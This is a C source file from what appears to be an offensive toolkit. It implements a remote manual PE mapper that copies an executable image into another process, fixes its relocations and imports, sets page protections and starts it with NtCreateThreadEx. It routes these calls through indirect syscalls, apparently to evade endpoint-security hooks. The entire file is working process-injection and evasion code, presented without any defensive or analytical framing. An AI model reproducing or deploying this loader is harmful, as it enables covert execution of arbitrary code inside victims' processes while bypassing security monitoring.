// manual_map.c — remote manual PE mapper (syscall-backed).
// Stages the PE locally (headers + sections + relocs + IAT resolved against
// system DLLs sharing their base per boot), writes once via NtWriteVirtual
// Memory, protects per-section, kicks the entry via NtCreateThreadEx. Caller
// holds the process handle open (e.g. from CreateProcessWithTokenW).

#include "../../include/prism.h"

extern NTSTATUS NTAPI IndirectSyscall5(PVOID, PVOID, PVOID, PVOID, PVOID, DWORD, PVOID);
extern NTSTATUS NTAPI IndirectSyscall6(PVOID, PVOID, PVOID, PVOID, PVOID, PVOID, DWORD, PVOID);
extern NTSTATUS NTAPI IndirectSyscall11(PVOID, PVOID, PVOID, PVOID, PVOID, PVOID, PVOID,
                                        PVOID, PVOID, PVOID, PVOID, DWORD, PVOID);

#define STATUS_UNSUCCESSFUL   ((NTSTATUS)0xC0000001L)
#define THREAD_ALL_ACCESS_NT  0x1FFFFF

static NTSTATUS sys_alloc_vm(HANDLE hProc, PVOID* base, PSIZE_T size,
                             ULONG allocType, ULONG protect) {
    DWORD  ssn    = syscall_get_ssn("NtAllocateVirtualMemory");
    PVOID  gadget = syscall_get_addr("NtAllocateVirtualMemory");
    if (ssn && gadget) {
        return IndirectSyscall6((PVOID)hProc, (PVOID)base, (PVOID)size,
                                (PVOID)(ULONG_PTR)0,
                                (PVOID)(ULONG_PTR)allocType,
                                (PVOID)(ULONG_PTR)protect, ssn, gadget);
    }
    PVOID p = VirtualAllocEx(hProc, *base ? *base : NULL, *size, allocType, protect);
    if (!p) return STATUS_NO_MEMORY;
    *base = p;
    return 0;
}

static NTSTATUS sys_protect_vm(HANDLE hProc, PVOID base, SIZE_T size,
                               ULONG newProtect, PULONG oldProtect) {
    DWORD  ssn    = syscall_get_ssn("NtProtectVirtualMemory");
    PVOID  gadget = syscall_get_addr("NtProtectVirtualMemory");
    if (ssn && gadget) {
        PVOID  baseArg = base;
        SIZE_T sizeArg = size;
        return IndirectSyscall5((PVOID)hProc, (PVOID)&baseArg, (PVOID)&sizeArg,
                                (PVOID)(ULONG_PTR)newProtect,
                                (PVOID)oldProtect, ssn, gadget);
    }
    DWORD old = 0;
    BOOL ok = VirtualProtectEx(hProc, base, size, newProtect, &old);
    if (oldProtect) *oldProtect = old;
    return ok ? 0 : STATUS_UNSUCCESSFUL;
}

static NTSTATUS sys_create_thread_ex(HANDLE hProc, PVOID start, PVOID arg,
                                     PHANDLE outThread) {
    DWORD  ssn    = syscall_get_ssn("NtCreateThreadEx");
    PVOID  gadget = syscall_get_addr("NtCreateThreadEx");
    if (ssn && gadget) {
        return IndirectSyscall11(
            (PVOID)outThread, (PVOID)(ULONG_PTR)THREAD_ALL_ACCESS_NT, NULL,
            (PVOID)hProc, (PVOID)start, (PVOID)arg,
            (PVOID)(ULONG_PTR)0, (PVOID)(ULONG_PTR)0,
            (PVOID)(ULONG_PTR)0, (PVOID)(ULONG_PTR)0, NULL, ssn, gadget);
    }
    HANDLE t = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)start, arg, 0, NULL);
    if (!t) return STATUS_UNSUCCESSFUL;
    *outThread = t;
    return 0;
}

static void apply_relocs(PBYTE local, PIMAGE_NT_HEADERS nt, ULONGLONG remote_base) {
    LONGLONG delta = (LONGLONG)remote_base - (LONGLONG)nt->OptionalHeader.ImageBase;
    if (delta == 0) return;
    PIMAGE_DATA_DIRECTORY dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir->VirtualAddress || !dir->Size) return;
    PIMAGE_BASE_RELOCATION reloc = (PIMAGE_BASE_RELOCATION)(local + dir->VirtualAddress);
    PBYTE end = (PBYTE)reloc + dir->Size;
    while ((PBYTE)reloc + sizeof(*reloc) <= end && reloc->SizeOfBlock) {
        DWORD count = (reloc->SizeOfBlock - sizeof(*reloc)) / sizeof(WORD);
        PWORD entries = (PWORD)((PBYTE)reloc + sizeof(*reloc));
        for (DWORD i = 0; i < count; i++) {
            if ((entries[i] >> 12) == IMAGE_REL_BASED_DIR64)
                *(ULONGLONG*)(local + reloc->VirtualAddress + (entries[i] & 0xFFF)) += delta;
        }
        reloc = (PIMAGE_BASE_RELOCATION)((PBYTE)reloc + reloc->SizeOfBlock);
    }
}

static BOOL resolve_iat(PBYTE local, PIMAGE_NT_HEADERS nt, DWORD img_size) {
    PIMAGE_DATA_DIRECTORY dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!dir->VirtualAddress || !dir->Size) return TRUE;
    PIMAGE_IMPORT_DESCRIPTOR imp = (PIMAGE_IMPORT_DESCRIPTOR)(local + dir->VirtualAddress);
    for (; imp->Name; imp++) {
        if (imp->Name >= img_size) return FALSE;
        HMODULE hMod = resolve_get_module((const char*)(local + imp->Name));
        if (!hMod) hMod = resolve_load_module((const char*)(local + imp->Name));
        if (!hMod) return FALSE;
        DWORD oft = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
        if (!oft) continue;
        PIMAGE_THUNK_DATA lk = (PIMAGE_THUNK_DATA)(local + oft);
        PIMAGE_THUNK_DATA iat = (PIMAGE_THUNK_DATA)(local + imp->FirstThunk);
        for (; lk->u1.AddressOfData; lk++, iat++) {
            if (IMAGE_SNAP_BY_ORDINAL(lk->u1.Ordinal)) return FALSE;
            DWORD hva = (DWORD)lk->u1.AddressOfData;
            if (hva >= img_size) return FALSE;
            PIMAGE_IMPORT_BY_NAME hint = (PIMAGE_IMPORT_BY_NAME)(local + hva);
            PVOID fn = resolve_get_proc(hMod, hint->Name);
            if (!fn) return FALSE;
            iat->u1.Function = (ULONG_PTR)fn;
        }
    }
    return TRUE;
}

BOOL manual_map_in_remote(HANDLE hProc, const void* pe, DWORD pe_len, HANDLE* out_thread) {
    if (out_thread) *out_thread = NULL;
    if (!pe || pe_len < sizeof(IMAGE_DOS_HEADER)) return FALSE;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)pe;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;
    if ((DWORD)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS) > pe_len) return FALSE;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((PBYTE)pe + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return FALSE;
    SIZE_T img_size = nt->OptionalHeader.SizeOfImage;
    if (img_size < nt->OptionalHeader.SizeOfHeaders || img_size > (16 * 1024 * 1024)) return FALSE;

    PBYTE local = (PBYTE)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, img_size);
    if (!local) return FALSE;
    DWORD hdr = nt->OptionalHeader.SizeOfHeaders;
    if (hdr > pe_len) hdr = pe_len;
    CopyMemory(local, pe, hdr);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].PointerToRawData + sec[i].SizeOfRawData > pe_len) continue;
        if ((SIZE_T)sec[i].VirtualAddress + sec[i].Misc.VirtualSize > img_size) continue;
        CopyMemory(local + sec[i].VirtualAddress,
                   (PBYTE)pe + sec[i].PointerToRawData, sec[i].SizeOfRawData);
    }

    PVOID remote_base = VirtualAllocEx(hProc, NULL, img_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote_base) { HeapFree(GetProcessHeap(), 0, local); return FALSE; }

    apply_relocs(local, nt, (ULONGLONG)remote_base);
    if (!resolve_iat(local, nt, (DWORD)img_size)) {
        HeapFree(GetProcessHeap(), 0, local); return FALSE;
    }

    SIZE_T done = 0;
    NTSTATUS st = syscall_write_virtual_memory(hProc, remote_base, local, img_size, &done);
    HeapFree(GetProcessHeap(), 0, local);
    if (st < 0) return FALSE;

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD ch = sec[i].Characteristics;
        ULONG prot = PAGE_READONLY;
        if ((ch & IMAGE_SCN_MEM_EXECUTE) && (ch & IMAGE_SCN_MEM_WRITE)) prot = PAGE_EXECUTE_READWRITE;
        else if (ch & IMAGE_SCN_MEM_EXECUTE) prot = PAGE_EXECUTE_READ;
        else if (ch & IMAGE_SCN_MEM_WRITE)   prot = PAGE_READWRITE;
        ULONG old = 0;
        sys_protect_vm(hProc, (PBYTE)remote_base + sec[i].VirtualAddress,
                       sec[i].Misc.VirtualSize ? sec[i].Misc.VirtualSize : 1, prot, &old);
    }

    PVOID entry = (PBYTE)remote_base + nt->OptionalHeader.AddressOfEntryPoint;
    HANDLE th = NULL;
    st = sys_create_thread_ex(hProc, entry, NULL, &th);
    if (st < 0 || !th) return FALSE;
    if (out_thread) *out_thread = th; else CloseHandle(th);
    return TRUE;
}
